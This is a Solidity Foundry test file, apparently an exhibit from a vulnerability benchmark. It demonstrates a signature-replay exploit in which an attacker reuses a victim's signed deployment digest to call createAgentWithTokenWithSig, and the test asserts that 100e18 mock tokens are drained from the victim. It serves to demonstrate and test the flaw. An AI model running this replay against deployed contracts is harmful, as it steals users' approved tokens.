// SPDX-License-Identifier: UNLICENSED
pragma solidity ^0.8.26;
import "./ExhibitHarness.sol";

contract Exploit_9006_L11_r1 is ExhibitHarness {
    function exploit() internal override {
        address victim = vm.addr(0xA11CE);
        address attacker = address(0xBEEF);

        _victim(victim);
        _attacker(attacker);
        _protocol(address(blueprint));
        _measureToken(address(mockToken));
        _impact("token_decimals", 18);
        _impact("cond_victim_signature", 1);
        _impact("cond_victim_extra_approval", 1);

        _setup(victim);

        bytes32 pid = keccak256("replay-project");
        string memory proposal = "proposal";
        string memory url = "app.crestal.network";
        bytes memory sig = _sign(pid, proposal, url);

        uint256 before = mockToken.balanceOf(victim);

        vm.prank(attacker);
        blueprint.createAgentWithTokenWithSig(pid, proposal, address(0), url, address(mockToken), sig);

        uint256 afterBal = mockToken.balanceOf(victim);
        assertEq(before - afterBal, 100e18, "victim drained via signature reuse");
    }

    function _setup(address victim) private {
        blueprint.addPaymentAddress(address(mockToken));
        blueprint.setCreateAgentTokenCost(address(mockToken), 100e18);
        mockToken.mint(victim, 1000e18);
        vm.prank(victim);
        mockToken.approve(address(blueprint), 1000e18);
    }

    function _sign(bytes32 pid, string memory proposal, string memory url)
        private
        view
        returns (bytes memory)
    {
        bytes32 digest = blueprint.getRequestDeploymentDigest(pid, proposal, url);
        (uint8 v, bytes32 r, bytes32 s) = vm.sign(0xA11CE, digest);
        return abi.encodePacked(r, s, v);
    }
}
